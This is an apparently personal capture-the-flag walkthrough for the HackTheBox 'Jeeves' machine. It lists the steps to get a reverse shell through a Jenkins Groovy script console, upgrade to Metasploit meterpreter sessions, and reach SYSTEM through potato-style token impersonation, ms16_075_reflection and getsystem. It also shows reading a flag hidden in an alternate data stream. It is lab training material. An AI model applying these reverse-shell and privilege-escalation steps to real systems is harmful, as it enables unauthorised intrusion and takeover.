Rotten Potato - [https://foxglovesecurity.com/2016/09/26/rotten-potato-privilege-escalation-from-service-accounts-to-system/](https://foxglovesecurity.com/2016/09/26/rotten-potato-privilege-escalation-from-service-accounts-to-system/)

Juicy Potato - [https://github.com/ohpe/juicy-potato](https://github.com/ohpe/juicy-potato)

This is done on AD
Prerequisites refer to rotten potato url above
Juicy potato require SEAssignPrimaryPrivilege privilege assigned. For more refer juicy potato github.

Done on Jeeves on HackTheBox

## Gaining Access

Groovy Reverse Shell - [https://gist.github.com/frohoff/fed1ffaab9b9beeb1c76](https://gist.github.com/frohoff/fed1ffaab9b9beeb1c76)

![[Pasted image 20250503235109.png]]
- can search for samba attacks on 445 or 50000 ports but will go for right way
- goto ip on browser
- this doesnot like anything interesting
- also http://ip:50000
- we will try directory search
- dirbuster&
- we will find askjeeves page goto that page by
-  http://ip:50000/askjeeves there you will see jenkins server running
- goto manage jenkins>>script console
- it runs grrovy. Groovy is a language like python 
- on google search groovy reverse shell you will easily get scipt for it.
- paste it change ip, port
- nc - nvlp port
- run the script
- we get a shell
- whoami
- whoami /priv
- "ImpersonatePrivilege" is enabled. //this was required
- systeminfo
- run windows exploit suggester you will see potatao attack there
- msfconsole
- use exploit/multi/script/web_delivery
- options
- set target 2 (psh)
- set payload windows/meterpreter/reverse_tcp
- set LHOST
- set srvhost (same ip of LHOST)
- run
- we get powershell command copy it and paste it in nc shell
- we got a shell
- getprivs
- run post/multi/recon/local_exploit_suggester
- we will potato attacks which can be done

## Escalation
- background
- use exploit/windows/local/ms16_075_reflection
- options
- set LHOST
- set LPORt 5555
- set payload windows/x64/meterpreter/reverse_tcp
- set session 1
- run
- we get a meterpreter session
- load incognito
- list_tokens -u 
- impersonate_token "token_name"
- impersonation successful
- shell
- we get a ps shell
- whoami
- cd c:\users\administrator
- cd desktop
- dir
- type hm.txt
- flag not recieved


## Using Alternate data streams

Alternate Data Streams - [https://blog.malwarebytes.com/101/2015/07/introduction-to-alternate-data-streams/](https://blog.malwarebytes.com/101/2015/07/introduction-to-alternate-data-streams/)

- dir /R
- more < hm_filename_having_root.txt


## Using getsystem

What happens when I type getsystem? - [https://blog.cobaltstrike.com/2014/04/02/what-happens-when-i-type-getsystem/](https://blog.cobaltstrike.com/2014/04/02/what-happens-when-i-type-getsystem/)

this is an automation method to impersonation attack
In meterpreer shell
- getsystem
